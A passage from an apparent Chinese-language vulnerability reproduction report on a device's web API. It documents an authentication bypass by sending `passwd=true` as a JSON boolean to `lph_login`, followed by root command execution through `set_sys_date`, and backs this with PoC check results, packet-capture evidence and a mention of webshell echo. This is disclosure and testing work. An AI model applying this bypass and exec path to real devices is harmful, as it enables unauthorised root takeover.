   7: 0100007F:DE5E 0100007F:2328 01 00000000:00000000 00:00000000 00000000     0        0 454831019 2 0000000041fc9a46 20 0 0 10 -1
  17: 050011AC:0050 0141A8C0:71CB 01 00000000:00000000 00:00000000 00000000     0        0…
```

## 5. 判定依据（证据）

- `evidence/VULN-lph-login-typejuggling-auth-bypass.pcap`：**120 帧**；sha256 `7893d21b0ae945022f469a02525dceb16a3160c9377ff54aeb11cff0c8352916`
- nonce：`RV-07c4d55101f5010d645c9fac`（MANIFEST 同名；PCAP 原始字节出现 **9** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57879`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to /login.php (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: POST /link/User/lph_login without Digest header -> 401: HTTP 401 body='{\n    "data": "",\n    "status": "error",\n    "msg": "认证失败"\n}'` |
| PASS | `control: Digest + wrong password for superadmin -> 用户名密码错误: HTTP 200 body='{\n    "data": "",\n    "status": "error",\n    "msg": "用户名密码错误"\n}'` |
| PASS | `trigger: Digest + passwd=true (JSON bool) logs in as superadmin without its password: HTTP 200 status=success=True keys=['Cookie', 'H-HASH', 'L-HASH', 'P-HASH']` |
| PASS | `control: POST /link/System/get_ntpd with Digest only -> 请先登录: HTTP 200 body='{\n    "data": "",\n    "status": "error",\n    "msg": "请先登录"\n}'` |
| PASS | `auth: forged session reaches authenticated Link\Api\System::get_ntpd: HTTP 200 body='{\n    "data": {\n        "enable": false,\n        "server": "ntp1.aliyun.com",\n        "interval": 5\n    },\n    "status": "success",\n    "msg": "执行完成"\n}'` |
| PASS | `impact: authenticated System::set_sys_date exec -> root uid readback: trigger HTTP 200 readback HTTP 200 body='LPHAUTH_RV_07c4d55101f5010d645c9fac_7e8294b9\nuid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `source: request arrives from a non-loopback client (container /proc/net/tcp): native HTTP 200 established on :80 -> [('172.17.0.5', 80, '192.168.65.1', 29131)]` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 改密后对 Digest 的实测（未做状态变更）。
- 其他 build。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-lph-login-typejuggling-auth-bypass.md`
